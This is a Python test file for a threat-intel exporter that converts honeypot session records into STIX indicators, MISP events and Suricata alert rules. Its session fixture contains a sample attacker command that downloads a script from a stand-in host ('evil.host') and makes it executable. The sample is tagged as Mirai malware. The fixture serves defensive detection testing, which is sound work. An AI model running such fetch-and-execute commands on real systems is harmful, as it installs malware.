"""Tests for STIX / MISP / Suricata intel export."""

import sys
import os

import pytest

sys.path.insert(0, os.path.join(os.path.dirname(__file__), ".."))

from analysis.intel_export import IntelExporter


@pytest.fixture
def exporter():
    return IntelExporter({"enabled": True})


@pytest.fixture
def session():
    return {
        "source_ip": "45.9.148.2",
        "commands_executed": [
            {"command": "wget http://evil.host/m.sh -O /tmp/m.sh"},
            {"command": "chmod +x /tmp/m.sh"},
        ],
        "malware_samples": ["a" * 64],
        "tags": ["reverse_shell", "malware:mirai"],
        "threat_score": 9,
        "files_downloaded": [],
    }


def test_stix_bundle_has_indicators(exporter, session):
    bundle = exporter.to_stix_bundle([session])
    assert bundle["type"] == "bundle"
    types = [o["type"] for o in bundle["objects"]]
    assert "identity" in types
    assert types.count("indicator") >= 2  # ip + url + hash


def test_stix_ids_are_deterministic(exporter, session):
    a = exporter.to_stix_bundle([session])
    b = exporter.to_stix_bundle([session])
    ids_a = sorted(o["id"] for o in a["objects"] if o["type"] == "indicator")
    ids_b = sorted(o["id"] for o in b["objects"] if o["type"] == "indicator")
    assert ids_a == ids_b


def test_stix_ip_pattern_present(exporter, session):
    bundle = exporter.to_stix_bundle([session])
    patterns = [o.get("pattern", "") for o in bundle["objects"]]
    assert any("ipv4-addr:value = '45.9.148.2'" in p for p in patterns)


def test_misp_event_attributes(exporter, session):
    event = exporter.to_misp_event(session)["Event"]
    values = [a["value"] for a in event["Attribute"]]
    assert "45.9.148.2" in values
    assert any("evil.host" in v for v in values)
    assert "a" * 64 in values
    assert event["threat_level_id"] == "1"  # score 9 -> high


def test_suricata_rules_wellformed(exporter, session):
    rules = exporter.to_suricata_rules([session])
    assert rules
    for r in rules:
        assert r.startswith("alert ")
        assert "sid:" in r and "rev:1" in r
    assert any("evil.host" in r for r in rules)


def test_suricata_sids_unique(exporter, session):
    rules = exporter.to_suricata_rules([session, session])
    sids = [r.split("sid:")[1].split(";")[0] for r in rules]
    assert len(sids) == len(set(sids))


def test_write_helpers(tmp_path, exporter, session):
    stix_path = tmp_path / "b.stix.json"
    rules_path = tmp_path / "b.rules"
    exporter.write_bundle([session], str(stix_path))
    exporter.write_suricata([session], str(rules_path))
    assert stix_path.read_text().strip().startswith("{")
    assert "alert " in rules_path.read_text()
